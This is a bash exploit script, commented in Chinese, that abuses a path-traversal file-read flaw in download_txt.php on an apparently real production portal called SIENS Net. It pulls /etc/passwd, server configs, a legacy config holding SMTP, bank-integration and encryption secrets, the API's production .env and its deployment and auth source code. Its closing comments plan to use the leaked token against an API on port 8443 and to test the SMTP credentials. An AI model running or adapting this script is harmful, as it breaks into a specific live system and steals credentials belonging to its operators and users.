#!/usr/bin/env bash
# SIENS Net 门户（生产实例）download_txt.php 任意文件读取
#   → 生产 .env / legacy 配置 / SIENSAPI 源码全量泄露
# 用法: ./siens_prod_download_txt_lfi_secrets.sh https://<HOST>
# 说明: 凭据值在本文件里一律以 <REDACTED> 表示，命中后自行从回包取原值，勿落盘/勿入库。
set -u
HOST="${1:?usage: $0 https://<HOST>}"
OUT="dlprod_$$"; mkdir -p "$OUT"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'

# --- 1) 成对取半匿名会话：Cookie 与正文 var sessao 必须同一次 GET ---
curl -sk --noproxy '*' -A "$UA" -c "$OUT/ck.txt" "$HOST/index.php" -o "$OUT/index.html"
SID=$(grep -oP 'var\s+sessao\s*=\s*"\K[0-9a-f]+' "$OUT/index.html" | head -1)
[ -n "${SID:-}" ] || { echo "[-] 首页无 var sessao，不是 SIENS 线或页面已变"; exit 1; }
grep -q "$SID" "$OUT/ck.txt" || echo "[!] Cookie 与 sessao 可能不同源，后面可能只拿到跳转壳"
echo "[+] sessao=$SID"

dl() { # dl <服务端路径> <本地文件名>
  curl -sk --noproxy '*' -A "$UA" -b "$OUT/ck.txt" -D "$OUT/$2.hdr" \
    "$HOST/includes/download_txt.php?sessao=$SID&arquivo=$1" -o "$OUT/$2"
  printf '[%-28s] %-24s size=%s\n' "$2" "$(head -1 "$OUT/$2.hdr" | tr -d '\r')" "$(wc -c <"$OUT/$2")"
  grep -i '^content-disposition' "$OUT/$2.hdr" | tr -d '\r'
  sleep 1   # 串行 ~0.6 req/s
}

# --- 2) 一击定性：绝对路径 ---
dl "/etc/passwd" passwd
head -1 "$OUT/passwd"    # 期望 root:x:0:0:root:/root:/bin/bash

# --- 3) 相对穿越复验（证明无固定前缀拼接） ---
dl "../../../../../../etc/passwd" passwd.rel

# --- 4) 环境与布局 ---
dl "/etc/hostname"                     hostname
dl "/etc/os-release"                   os-release
dl "/etc/apache2/sites-enabled/default-ssl.conf" apache-ssl.conf   # 443 DocumentRoot
dl "/etc/apache2/sites-enabled/000-default.conf" apache-80.conf    # 80 DocumentRoot
dl "/proc/net/tcp"                     proc-net-tcp

# --- 5) legacy 配置（SMTP/SICOOB/siensapi autorizado/AES 会话密钥/reCAPTCHA 明文） ---
dl "/siens/v8/siensnet/config/padrao.inc.php" padrao.inc.php
grep -E "ENV|MAIL_|USERWS|PASSWS|SIENSAPI|SICOOB|CRIPT_|RECAPTCHA" "$OUT/padrao.inc.php" | sed 's/=.*/=<REDACTED>/'

# --- 6) SIENSAPI v8：生产 .env + 路由 + 部署控制器（供应链入口） ---
dl "/siens/v8/siensapi/.env"                                        dotenv
grep -E '^[A-Z_]+=' "$OUT/dotenv" | sed 's/=.*/=<REDACTED>/'
dl "/siens/v8/siensapi/start/routes.js"                             routes.js
grep -nE "deploy|Route\.(get|post)|middleware" "$OUT/routes.js" | head -50
dl "/siens/v8/siensapi/app/Controllers/Http/DeployController.js"    DeployController.js
dl "/siens/v8/siensapi/app/Middleware/TokenValidator.js"            TokenValidator.js 2>/dev/null
grep -nE "user-agent|userAgent|bypass|authorizado" "$OUT/TokenValidator.js" 2>/dev/null

echo "[*] 输出目录: $OUT"
echo "[*] 判据: 200 + attachment + 无 Location + 正文可读 = LFI 成立"
echo "[*] 下一步: 用泄漏的 autorizado 打 siensapi:8443 做正控；SMTP 只做 AUTH 验真不投递；"
echo "          DB 为私有 RDS（域名可能 NXDOMAIN），需目标侧代码执行/SSRF 才能落地 SQL。"